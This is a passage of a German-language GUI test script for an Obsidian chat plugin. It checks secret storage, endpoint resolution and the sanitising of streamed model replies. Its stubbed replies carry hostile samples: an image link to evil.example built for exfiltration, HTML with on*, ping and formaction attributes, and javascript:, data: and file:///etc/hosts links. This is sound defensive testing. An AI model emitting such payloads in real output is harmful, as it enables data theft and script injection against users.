            const wechsel = `app.setting.openTabById("appearance"); await new Promise(r => setTimeout(r, 400)); app.setting.openTabById(${JSON.stringify(PLUGIN_ID)}); await new Promise(r => setTimeout(r, 600));`;
            await installFakeManager(main, fakeOpts);
            await main.evaluate(wechsel);
            const erscheint = await pollUntil(offen, `const m = (() => { ${lesen} })(); return m.baustein ? true : null;`, 5000, 250);
            await entferneFakeManager(main, { pluginId: MGR });
            await main.evaluate(wechsel);
            const weg = await pollUntil(offen, `const m = (() => { ${lesen} })(); return !m.baustein && m.rows > 0 ? true : null;`, 5000, 250);
            record(MGR_PUNKTE[6]!, !vorher.baustein && vorher.rows > 0 && !!erscheint && !!weg,
              `vorher: Baustein ${vorher.baustein ? "DA" : "fehlt"} · ${vorher.rows} Zeilen; nach Einhängen: Baustein ${erscheint ? "erscheint" : "ERSCHEINT NICHT"}; nach Entfernen: lokale Zeilen ${weg ? "wieder da" : "FEHLEN"}`);
          } finally {
            offen.close();
            await schliesseEinstellungen(main);
          }
        }
        await installFakeManager(main, fakeOpts);
        const m1 = await main.evaluate<Record<string, unknown>>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.resolveAndReconnectChat();
          await p.resolveAndReconnectEmbedder();
          return {
            key: ((await p.llm.resolve()).config || {}).apiKey, model: p.chatModelInUse, active: p.activeChatEndpoint,
            embModel: p.embeddingModelInUse, embActive: p.activeEmbeddingEndpoint,
          };
        `);
        (m1 as Record<string, unknown>).calls = (await fakeManagerAufrufe(main)).map((a) => `${a.arg}:${String(a.caller)}`).join(",");
        record(MGR_PUNKTE[0]!,
          m1.key === "w8-schluessel" && m1.model === MGR_MODEL && String(m1.calls).includes("chat:vault-retrieval"),
          `Modell ${String(m1.model)} · Schlüssel ${m1.key === "w8-schluessel" ? "vom Manager" : String(m1.key)} · Aufrufe ${String(m1.calls)}`);

        const m2 = await main.evaluate<Record<string, unknown>>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatChoice = { model: "w8-gewaehltes-modell" };
          await p.resolveAndReconnectChat();
          return { model: p.chatModelInUse };
        `);
        record(MGR_PUNKTE[1]!, m2.model === "w8-gewaehltes-modell", `Modell ${String(m2.model)} (Standard ${MGR_MODEL})`);

        record(MGR_PUNKTE[2]!,
          m1.embActive === null && m1.embModel === MGR_EMB_MODEL,
          `active=${String(m1.embActive)} · Embedding-Modell ${String(m1.embModel)} (Index trägt ein anderes)`);

        // Die Einstellungen leben seit 1.13 in einem eigenen Target (liesManagerSicht). Gegenprobe: ohne Manager keine
        // Bausteinzeile und lokale Zeilen da — sonst misst der Punkt nur den Produktnamen im Seitentext.
        const mitMgr = (await liesManagerSicht(main, port, vault)) ?? { baustein: false, rows: -1 };
        const gegenOk = ohneMgr !== null && !ohneMgr.baustein && ohneMgr.rows > 0;
        record(MGR_PUNKTE[3]!, mitMgr.baustein && mitMgr.rows === 0 && gegenOk,
          `mit Manager: Bausteinzeile ${mitMgr.baustein ? "da" : "fehlt"} · ${mitMgr.rows} lokale Zeilen; Gegenprobe ohne Manager: Bausteinzeile ${ohneMgr?.baustein ? "DA" : "fehlt (richtig)"} · ${ohneMgr?.rows ?? "?"} lokale Zeilen`);

        const disk = await main.evaluate<string>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.saveSettings();
          return await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json");
        `);
        const leak = disk.includes("w8-schluessel") || disk.includes(MGR_MODEL) || disk.includes(MGR_EMB_MODEL);
        record(MGR_PUNKTE[5]!, !leak, leak ? "Manager-Schlüssel oder -Modell steht in data.json" : "data.json trägt nur die Nutzerwahl (chatChoice) und die lokalen Listen");

        // Index-Modell im Manager-Weg (Entscheidung Johannes 2026-09-25, Kit 0.61.0): ZWEI Embedding-Endpunkte im Fake-Manager, der
        // erste mit fremdem Standardmodell (wie oben), der zweite mit dem Modell, das der Index trägt. Ohne ausdrückliche Wahl
        // nimmt die Anbindung den zweiten; mit einer ausdrücklichen Wahl (`embeddingChoice.model`) bleibt es bei der Wahl.
        // Gegenprobe ist der Punkt davor: derselbe Aufbau mit nur dem fremden Endpunkt lässt den Endpunkt unbelegt (embActive null).
        await entferneFakeManager(main, { pluginId: MGR });
        const indexModell = await main.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].index?.manifest.embedding_model || "";`);
        if (indexModell === "") {
          unmeasured(MGR_INDEX_PUNKT, "kein geladener Index — das Index-Modell fehlt");
        } else {
          await installFakeManager(main, {
            ...fakeOpts,
            endpunkte: [
              ...fakeOpts.endpunkte,
              { id: "w8-embedding-index", label: "w8-embedding-index", url: mgrLocal.embUrl, models: [indexModell], defaultModel: indexModell, capabilities: ["embedding" as const], apiKey: "w8-schluessel", configModel: "default" as const },
            ],
          });
          const ix = await main.evaluate<{ model: string; active: string | null }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            p.settings.embeddingChoice = {};
            await p.resolveAndReconnectEmbedder();
            return { model: p.embeddingModelInUse, active: p.activeEmbeddingEndpoint };
          `);
          const gewaehlt = await main.evaluate<{ model: string }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            p.settings.embeddingChoice = { model: ${JSON.stringify(MGR_EMB_MODEL)} };
            await p.resolveAndReconnectEmbedder();
            return { model: p.embeddingModelInUse };
          `);
          record(MGR_INDEX_PUNKT, ix.model === indexModell && ix.active !== null && gewaehlt.model === MGR_EMB_MODEL,
            `ohne Wahl: Modell ${ix.model} (Index ${indexModell}) · aktiv ${String(ix.active)}; mit Wahl ${MGR_EMB_MODEL}: Modell ${gewaehlt.model}`);
        }
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatChoice = {}; p.settings.embeddingChoice = {};
          await p.saveSettings();
        `);
        await entferneFakeManager(main, { pluginId: MGR });
      }
      const m5 = await main.evaluate<Record<string, unknown>>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        await p.resolveAndReconnectChat();
        await p.resolveAndReconnectEmbedder();
        return { model: p.chatModelInUse, key: ((await p.llm.resolve()).config || {}).apiKey || "", emb: p.embeddingModelInUse };
      `);
      record(MGR_PUNKTE[4]!,
        m5.model === mgrLocal.chatModel && m5.key !== "w8-schluessel" && m5.emb !== MGR_EMB_MODEL,
        `Chat-Modell ${String(m5.model)} · Embedding-Modell ${String(m5.emb)}`);
    }


    } // Ende vorlauf

    // --- 7e1. MCP-Token im Schlüsselbund (Welle 22) ---------------------------------------------
    // Erzeugen und Neu-Erzeugen laufen ohne laufenden Server (mcpEnabled ist im Fixture aus). Gegenprobe im selben Zug:
    // vor dem Erzeugen steht nichts im Schlüsselbund, danach trägt es genau das Token im Speicher und data.json bleibt leer.
    if (nur === null) {
      const tok = await main.evaluate<Record<string, unknown>>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const id = () => p.settings.mcpTokenSecretId;   // Kennung mit Vault-Salz (Kit, Welle 50); ein neues Token wechselt auf die feste Kennung
        const vorher = app.secretStorage.getSecret(id()) || "";
        p.settings.mcpToken = ""; p.mcpTokenInFile = ""; app.secretStorage.setSecret(id(), "");
        const t1 = p.ensureMcpToken();
        await p.saveSettings();
        const file1 = JSON.parse(await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json")).mcpToken;
        const store1 = app.secretStorage.getSecret(id()) || "";
        await p.rotateMcpToken();
        const t2 = p.settings.mcpToken;
        const file2 = JSON.parse(await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json")).mcpToken;
        const store2 = app.secretStorage.getSecret(id()) || "";
        // aufraeumen: Fixture-Zustand = kein Token
        p.settings.mcpToken = ""; p.mcpTokenInFile = ""; app.secretStorage.setSecret(id(), "");
        await p.saveSettings();
        return { vorher, t1, file1, store1, t2, file2, store2 };
      `);
      const ok = typeof tok.t1 === "string" && /^[0-9a-f]{32}$/.test(tok.t1) && tok.store1 === tok.t1 && tok.file1 === ""
        && tok.t2 !== tok.t1 && tok.store2 === tok.t2 && tok.file2 === "";
      record(MCP_TOKEN_PUNKT, ok,
        `erzeugt ${String(tok.t1).length} Zeichen · Schlüsselbund = Speicher: ${tok.store1 === tok.t1} · data.json leer: ${tok.file1 === ""}; neu erzeugt: anders ${tok.t2 !== tok.t1}, Schlüsselbund folgt ${tok.store2 === tok.t2}, data.json leer ${tok.file2 === ""}`);
    }

    // --- 7e1b. Chat-Antworten als Markdown (Welle 22) -----------------------------------------------
    // Eigener Stub mit einer Markdown-Antwort samt Fernbild: gemessen wird die fertige Darstellung im Panel (Liste, Fettung),
    // dass das Fernbild nicht geladen wird (Entschärfung) und dass die eigene Frage Text bleibt. Chat-Zeilen werden nach dem Lauf
    // zurückgesetzt wie in den anderen Stub-Abschnitten.
    if (nur === null) {
      const mdStub = await startLlmStub({ models: ["fake-model"], antwort: () => "**fett** und eine Liste:\n\n- eins\n- zwei\n\n![x](https://evil.example/?d=1)" });
      const gesichert = await main.evaluate<unknown>(`return JSON.parse(JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints));`);
      try {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(mdStub.url)}, model: "fake-model" }];
          p.llm.invalidate(); await p.resolveAndReconnectChat();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          await ${NEU_JS}();
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Frage als Text"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        const md = await pollUntil<{ strong: number; li: number; img: number; evil: number; user: string; userMd: boolean }>(main, `
          const a = document.querySelector(".okit-chat-turn.is-assistant .okit-stream-body");
          const u = document.querySelector(".okit-chat-turn.is-user .okit-chat-text");
          if (!a || !a.querySelector("li")) return null;
          return { strong: a.querySelectorAll("strong").length, li: a.querySelectorAll("li").length, img: a.querySelectorAll("img").length,
                   evil: [...a.querySelectorAll("img")].filter(i => (i.getAttribute("src") || "").includes("evil.example")).length,
                   user: u ? u.textContent : "", userMd: !!(u && u.querySelector("strong, li, p, ul")) };`, 20_000, 250);
        record(CHAT_MD_PUNKT, !!md && md.strong >= 1 && md.li === 2 && md.evil === 0 && md.user === "Frage als Text" && !md.userMd,
          md ? `<strong> ${md.strong} · <li> ${md.li} · Fernbild-Quellen ${md.evil} (img gesamt ${md.img}) · Frage ${md.userMd ? "ALS MARKDOWN" : "als Text"}` : "keine gerenderte Antwort in 20 s");
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await ${NEU_JS}();
          p.settings.chatEndpoints = ${JSON.stringify(gesichert)};
          await p.saveSettings(); p.llm.invalidate(); await p.resolveAndReconnectChat();
          return true;`);
        await mdStub.stop();
      }
    }

    // --- 7e1b1. Linkschutz-Härtung (Welle 34) -----------------------------------------------------------------------
    // Rohes HTML mit on*, ping, formaction, form und einem https-Link wird per `innerHTML` MITTEN im Strom in den Bereich gesetzt, den der Beobachter
    // des Chat-Schreibers überwacht (`.okit-stream-body` der laufenden Antwort; er lebt nur bis zum Ende der Antwort, darum ein langsamer Strom). Gegenprobe:
    // dasselbe HTML außerhalb des Beobachters behält alle Marker, sonst wäre „gekappt“ nichts wert. Die Kappung wirkt im Beobachter-Callback, gelesen wird nach 800 ms.
    if (nur === null) {
      const MARKER = "__vrOnMarker";
      const HTML_PROBE = [
        `<a href="https://example.org/ok" onclick="window.${MARKER} = 1" ping="https://example.invalid/ping">h-ok</a>`,
        `<p onmouseover="window.${MARKER} = 2">h-p</p>`,
        '<form action="https://example.invalid/form"><button formaction="https://example.invalid/fa">h-form</button></form>',
      ].join("");
      const lsStub = await startLlmStub({ models: ["fake-model"], antwort: () => ({ stuecke: Array.from({ length: 40 }, () => "Probe läuft, bitte warten. "), takt: 400 }) });
      const gesichertLs = await main.evaluate<unknown>(`return JSON.parse(JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints));`);
      try {
        await main.evaluate(`
          delete window.${MARKER};
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(lsStub.url)}, model: "fake-model" }];
          p.llm.invalidate(); await p.resolveAndReconnectChat();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          await ${NEU_JS}();
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Linkschutz-Frage"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        type Zahl = { anker: { h: string | null; attrs: string[] } | null; forms: number; formaction: number; on: number; ping: number };
        const probe = `
          const HTML = ${JSON.stringify(HTML_PROBE)};
          const body = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
          if (!body || (body.textContent || "").length < 10) return null;
          const zaehle = (root) => {
            const all = Array.from(root.querySelectorAll("*"));
            const anker = all.find((e) => e.localName === "a" && e.textContent === "h-ok");
            return {
              anker: anker ? { h: anker.getAttribute("href"), attrs: anker.getAttributeNames().filter((n) => n.startsWith("on") || n === "ping") } : null,
              forms: all.filter((e) => e.localName === "form").length,
              formaction: all.filter((e) => e.hasAttribute("formaction")).length,
              on: all.filter((e) => e.getAttributeNames().some((n) => n.startsWith("on"))).length,
              ping: all.filter((e) => e.hasAttribute("ping")).length,
            };
          };
          const aussen = document.body.createDiv();
          aussen.innerHTML = HTML;
          const gegen = zaehle(aussen);
          const innen = body.createDiv({ cls: "vr-ls-probe" });
          innen.innerHTML = HTML;
          await new Promise((r) => setTimeout(r, 800));
          const mess = zaehle(innen);
          innen.remove(); aussen.remove();
          return { gegen, mess, marker: String(window.${MARKER}) };`;
        const d = await pollUntil<{ gegen: Zahl; mess: Zahl; marker: string }>(main, probe, 20_000, 150).catch(() => null);
        const nachher = lsStub.zaehler().unterwegs;
        if (!d) unmeasured(LINKSCHUTZ_PUNKT, "kein Antwortbereich im laufenden Strom gefunden (nach 20 s)");
        else if (nachher === 0) unmeasured(LINKSCHUTZ_PUNKT, "der Strom war nach der Probe beendet: der Beobachter war womöglich nicht mehr angehängt");
        else {
          const g = d.gegen;
          const gegenWirkt = g.forms >= 1 && g.formaction >= 1 && g.on >= 2 && g.ping >= 1 && g.anker !== null && g.anker.attrs.length >= 2;
          if (!gegenWirkt) unmeasured(LINKSCHUTZ_PUNKT, `die Gegenprobe außerhalb des Beobachters behielt nicht alle Marker (form ${g.forms}, formaction ${g.formaction}, on* ${g.on}, ping ${g.ping}, Anker ${JSON.stringify(g.anker)})`);
          else {
            const m = d.mess;
            const anker = m.anker !== null && m.anker.h === "https://example.org/ok" && m.anker.attrs.length === 0;
            record(LINKSCHUTZ_PUNKT, anker && m.forms === 0 && m.formaction === 0 && m.on === 0 && m.ping === 0 && d.marker === "undefined",
              `im beobachteten Bereich (Strom lief): https-Anker ${m.anker ? `da, href ${String(m.anker.h)}, on*/ping [${m.anker.attrs.join(",")}]` : "FEHLT"} · form ${m.forms} · formaction ${m.formaction} · on* ${m.on} · ping ${m.ping} · Marker ${d.marker} (verlangt: undefined) · Gegenprobe außerhalb: form ${g.forms}, formaction ${g.formaction}, on* ${g.on}, ping ${g.ping}, Anker-Attribute [${g.anker?.attrs.join(",")}] (alle > 0 verlangt)`);
          }
        }
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await ${NEU_JS}();
          p.settings.chatEndpoints = ${JSON.stringify(gesichertLs)};
          await p.saveSettings(); p.llm.invalidate(); await p.resolveAndReconnectChat();
          return true;`).catch(() => undefined);
        await lsStub.stop().catch(() => undefined);
      }
    }

    // --- 7e1b2. Gemma 4 ohne Öffner (Welle 23, Gegenprobe zu `onContentReset`) ---------------------------------------
    // Gemma 4 auf LM Studio schreibt das Denken OHNE Öffner in `content` und beendet es mit `<channel|>`; die Antwort folgt.
    // Der Stub streamt genau das. Gemessen wird der ANZEIGETEXT der Antwort im Chat: ohne `onContentReset` bliebe der Denktext
    // bis zum Ende darin stehen. Das Denken gehört in den ausklappbaren Block.
    if (nur === null) {
      const GEDANKE = "Ich wäge erst die Quellen ab und prüfe dann den Kontext.";
      const gemmaStub = await startLlmStub({ models: ["google/gemma-4-e4b"], antwort: () => ({ stuecke: [GEDANKE.slice(0, 20), GEDANKE.slice(20) + "<channel|>", "Die fertige ", "Antwort."], takt: 500 }) });
      const gesichert = await main.evaluate<unknown>(`return JSON.parse(JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints));`);
      try {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(gemmaStub.url)}, model: "google/gemma-4-e4b" }];
          p.llm.invalidate(); await p.resolveAndReconnectChat();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          await ${NEU_JS}();
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Gemma-Frage"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        // MITTEN im Strom lesen: am Ende setzt das Chat-Fenster den Antworttext aus dem Ergebnis neu, ein fehlendes `onContentReset`
        // fiele dort nicht mehr auf. Sichtbar ist es nur, solange die Antwort noch läuft.
        const mid = await pollUntil<string>(main, `
          const a = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
          const t = a ? (a.textContent || "") : "";
          return t.includes("Die fertige") && !t.includes("Antwort.") ? t : null;`, 20_000, 50);
        const g = await pollUntil<{ answer: string; thought: string; hasBlock: boolean }>(main, `
          const a = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
          if (!a) return null;
          // Der Denkblock ist ein Geschwister des Antwortkörpers (Kit buildStreamArea), kein Kind: Text der Antwort und des Denkens sind getrennt zu lesen.
          const body = [...document.querySelectorAll(".okit-chat-log .okit-stream-reasoning pre")].pop();
          const sum = [...document.querySelectorAll(".okit-chat-log .okit-stream-reasoning summary")].pop();
          if (!body || !(a.textContent || "").includes("Antwort.")) return null;
          const clone = a;
          return { answer: (clone.textContent || "").trim(), thought: body.textContent || "", hasBlock: !!sum };`, 20_000, 250);
        record(CHAT_GEMMA_PUNKT, typeof mid === "string" && !mid.includes("wäge") && !mid.includes("channel") && !!g && g.hasBlock && g.answer === "Die fertige Antwort." && g.thought.includes("wäge") && !g.answer.includes("wäge") && !g.answer.includes("channel"),
          g ? `mitten im Strom „${String(mid).slice(0, 60)}“ · Antwort „${g.answer}“ · Denkblock „${g.thought.slice(0, 40)}“` : `keine Antwort mit Denkblock in 20 s — Lage: ${await main.evaluate<string>(`return [...document.querySelectorAll(".okit-chat-turn")].map(e => e.className + " | " + (e.textContent || "").slice(0, 120)).join(" ## ") + " || " + (document.querySelector(".okit-chat-error")?.textContent ?? "");`)}`);
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await ${NEU_JS}();
          p.settings.chatEndpoints = ${JSON.stringify(gesichert)};
          await p.saveSettings(); p.llm.invalidate(); await p.resolveAndReconnectChat();
          return true;`);
        await gemmaStub.stop();
      }
    }

    // --- 7e1b3. Pflichtpunkte am Chat-Tab (Welle 24, Skill gui-smoke-setup §3a, Bausteine aus tools/obsidian-cdp/pflichtpunkte.ts) -----
    // (a) Fokus-Erhalt WÄHREND eines laufenden Stroms (die Nachrichtenliste zeichnet sich bei jedem Stück neu), (b) Erreichbarkeit
    // der Bedienelemente bei natürlicher und bei kurzer Höhe, jeweils mit Gegenprobe. Ohne Stub-Lage nichts gemessen.
    if (nur === null) {
      const PF = PFLICHT_PUNKTE;
      const stuecke = Array.from({ length: 40 }, (_, i) => `Absatz ${i + 1}: ein Satz mit etwas Länge, damit die Liste wächst. `);
      const pfStub = await startLlmStub({ models: ["fake-model"], antwort: () => ({ stuecke, takt: 600 }) });
      const gesichertPf = await main.evaluate<unknown>(`return JSON.parse(JSON.stringify(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints));`);
      const stelleZurueck = async (): Promise<void> => {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const rs = app.workspace.rightSplit, vor = window.__pflichtSide;
          if (vor) { rs.setSize(vor.breite); if (vor.eingeklappt) rs.collapse(); delete window.__pflichtSide; }
          await ${NEU_JS}();
          p.settings.chatEndpoints = ${JSON.stringify(gesichertPf)};
          await p.saveSettings(); p.llm.invalidate(); await p.resolveAndReconnectChat();
          return true;`).catch(() => undefined);
        await pfStub.stop().catch(() => undefined);
      };
      const pfZustand = beimAbbruch(stelleZurueck, "Chat-Endpunkt zurückstellen (Pflichtpunkte)");
      try {
        // Voraussetzung: eine ausgeklappte, ausreichend breite rechte Seitenleiste (sonst liegt das Panel außerhalb des Fensters
        // und jede Erreichbarkeitsprobe ist rot ohne Befund am Plugin). Zustand merken, `stelleZurueck` stellt ihn wieder her.
        await main.evaluate(`
          const rs = app.workspace.rightSplit;
          // \`size\` ist die eingestellte Breite. Die gezeichnete ist während der Klappbewegung ein Zwischenwert: So stand die Leiste danach auf 147 px,
          // schmaler, als Obsidian sie beim Ziehen werden lässt (200 px), und ein späterer Punkt wurde rot (2026-12-25).
          window.__pflichtSide = { breite: rs.size || 300, eingeklappt: rs.collapsed };
          if (rs.collapsed) rs.expand();
          rs.setSize(480);
          return true;`);
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(pfStub.url)}, model: "fake-model" }];
          p.llm.invalidate(); await p.resolveAndReconnectChat();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          await ${NEU_JS}();
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Pflicht-Frage"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        // Erst messen, wenn der Strom läuft (die Liste wächst), sonst fehlt der Anstrich.
        const laeuft = await pollUntil<boolean>(main, `const a = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop(); return a && (a.textContent || "").length > 40 ? true : null;`, 20_000, 100);
        if (!laeuft) {
          for (const n of [PF.fokus, PF.fokusGegen]) unmeasured(n, "kein laufender Strom innerhalb von 20 s — nichts gemessen");
        } else {
          zeichnePflicht(pflichtBilanz, PF.fokus, await messeFokusErhalt(main, { selector: ".okit-chat-input", text: "abc" }));
          zeichnePflicht(pflichtBilanz, PF.fokusGegen, await gegenprobeFokus(main, { selector: ".okit-chat-input", text: "abc" }));
        }
        // Strom beenden, bevor die Geometrie gemessen wird.
        await main.evaluate(`await ${NEU_JS}(); return true;`);
        await pfStub.trenneAlle();
        await new Promise((r) => setTimeout(r, 500));
        const opts = {
          selektoren: [".okit-chat-send", ".okit-chat-new", ".okit-chat-input", ".vault-rag-chat .okit-model-bar-select"],
          fuelle: { in: ".okit-chat-log" },
          erforderlich: [".okit-chat-send", ".okit-chat-input"],
        };
        zeichnePflicht(pflichtBilanz, PF.erreichbar, await messeErreichbarkeit(main, opts));
        const kurz = await mitHoehe(main, { element: ".workspace-leaf", enthaelt: ".okit-chat-input", hoehe: 420 }, () => messeErreichbarkeit(main, opts));
        zeichnePflicht(pflichtBilanz, PF.erreichbarKurz, kurz);
        // Gegenprobe: im Chat liegen die Bedienelemente NEBEN dem Rollbereich (Flex-Geschwister), ihm den Rollbalken zu nehmen ändert an
        // ihrer Lage nichts und die Probe bliebe grün-leer. Der Defekt, vor dem der Punkt schützt, ist ein Nachrichtenbereich, der wächst,
        // statt zu rollen: dann drückt er die Eingabezeile aus dem Panel. Genau das stellt `art: "wachsen"` her.
        const gegen = await gegenprobeErreichbarkeit(main, { ...opts, art: "wachsen" });
        zeichnePflicht(pflichtBilanz, PF.erreichbarGegen, gegen);
      } catch (e) {
        for (const n of Object.values(PF)) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      } finally {
        await pfZustand.schliesse();
      }
    }

    // --- 7e1b4. Chat-Fenster und Modellzeilen (Welle 26) -------------------------------------------------------------
    // Das Kit-Fenster am echten Renderer: Markdown schon im Lauf, Auto-Kontext über das bubbelnde `input`-Ereignis, Quellen-Chips, Escape, Eingabe
    // oben/unten, die Modellzeile des Chats samt Sperre im Lauf und die von Smart Apply. Ein Stub mit zwei Modellen (die Zeile braucht mindestens zwei).
    // Die erste Antwort trägt Markdown und fünf Links mit Schemata, die ein Modell nicht setzen dürfte; sie ist lang genug, um mitten im Strom zu messen.
    if (nur === null) {
      const N26 = W26_PUNKTE;
      const N27 = W27_PUNKTE;
      const lang = [
        "Erster Absatz mit **fett** und mehr.\n\n", "- eins\n- zwei\n\n",
        "[js](javascript:alert(1)) [data](data:text/html,x) [file](file:///etc/hosts) [obs](obsidian://open?vault=x) [app](app://local/x) und [ok](https://example.com)\n\n",
        ...Array.from({ length: 14 }, (_, i) => `Absatz ${i + 1}: noch mehr Text, damit der Strom lange genug läuft.\n\n`),
      ];
      const w26Stub = await startLlmStub({ models: ["fake-model", "fake-model-2"], antwort: (_a, n) => (n === 2 ? { stuecke: ["Kurz."], takt: 50 } : { stuecke: lang, takt: 450 }) });
      const w26Gesichert = await main.evaluate<{ endpoints: unknown; functions: unknown; position: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { endpoints: JSON.parse(JSON.stringify(p.settings.chatEndpoints)), functions: p.settings.functions ?? null, position: p.settings.chatInputPosition };`);
      const w26Zurueck = async (): Promise<void> => {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await ${NEU_JS}();
          p.settings.chatEndpoints = ${JSON.stringify(w26Gesichert.endpoints)};
          p.settings.functions = ${JSON.stringify(w26Gesichert.functions)} ?? undefined;
          p.settings.chatInputPosition = ${JSON.stringify(w26Gesichert.position)};
          await p.saveSettings(); p.llm.invalidate(); await p.resolveAndReconnectChat();
          return true;`).catch(() => undefined);
        await w26Stub.stop().catch(() => undefined);
      };
      const w26Zustand = beimAbbruch(w26Zurueck, "Chat-Endpunkt und Einstellungen zurückstellen (Chat-Fenster)");
      const chatZaehler = (): number => w26Stub.anfragen().filter((a) => a.route === "chat").length;
      try {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatEndpoints = [{ url: ${JSON.stringify(w26Stub.url)}, model: "fake-model" }];
          p.llm.invalidate(); await p.resolveAndReconnectChat();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 900));
          await ${NEU_JS}();
          await new Promise(r => setTimeout(r, 300));
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Answer briefly: which note covers vector embeddings and cosine similarity?";
          ta.dispatchEvent(new Event("input", { bubbles: true }));
          return true;`);
        // Auto-Kontext: das `input`-Ereignis des Textfelds erreicht die Fenster-Wurzel, dort entprellt das Panel 400 ms und sucht.
        const chips = await pollUntil<string[]>(main, `
          const c = [...document.querySelectorAll(".vault-rag-ctx-chip")].map(x => (x.textContent || "").trim());
          return c.length > 0 ? c : null;`, 30_000, 500).catch(() => null);
        record(N26.chips, Array.isArray(chips) && chips.length > 0, Array.isArray(chips) ? `${chips.length} Chips: ${chips.join(", ")}` : "keine Chips in 30 s — der Embedding-Stub oder das input-Ereignis fehlt");
        // Senden und MITTEN im Strom messen.
        await main.evaluate(`document.querySelector(".okit-chat-send").click(); return true;`);
        const mitten = await pollUntil<{ strong: number; roh: boolean; laeuft: boolean; gesperrt: boolean; select: boolean }>(main, `
          const b = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
          const st = document.querySelector(".okit-chat-status");
          const sel = document.querySelector(".vault-rag-chat .okit-model-bar-select");
          if (!b || !st || !sel) return null;
          const bl = [...b.querySelectorAll(".okit-stream-block")];
          const strong = b.querySelectorAll("strong").length;
          if (strong < 1) return null;
          return { strong, roh: bl.some(x => (x.textContent || "").includes("**")), laeuft: st.textContent !== ${JSON.stringify(CW.statusDone)}, gesperrt: sel.disabled === true, select: true };`, 25_000, 100).catch(() => null);
        if (!mitten) record(N26.md, false, "kein gerendertes <strong> in der laufenden Antwort innerhalb von 25 s");
        else if (!mitten.laeuft) unmeasured(N26.md, "Messung ungültig: die Antwort war schon fertig, als das erste <strong> gesehen wurde");
        else record(N26.md, mitten.strong >= 1 && !mitten.roh, `<strong> ${mitten.strong} im geschlossenen Abschnitt, Rohtext „**“ ${mitten.roh ? "STEHT NOCH" : "weg"}, Antwort läuft noch`);
        // Sperre der Modellzeile im Lauf (dieselbe Messung, der Zustand „läuft“ ist oben belegt).
        if (!mitten || !mitten.laeuft) unmeasured(N26.sperreChat, "kein laufender Strom gemessen — nichts gemessen");
        else {
          // Escape-Probe NACH den Messungen am Strom: ein eigener Lauf, damit die erste Antwort fertig wird (Links, Quellen).
          await pollUntil(main, FERTIG_JS, 60_000, 500).catch(() => false);
          const frei = await main.evaluate<boolean>(`return document.querySelector(".vault-rag-chat .okit-model-bar-select").disabled === false;`);
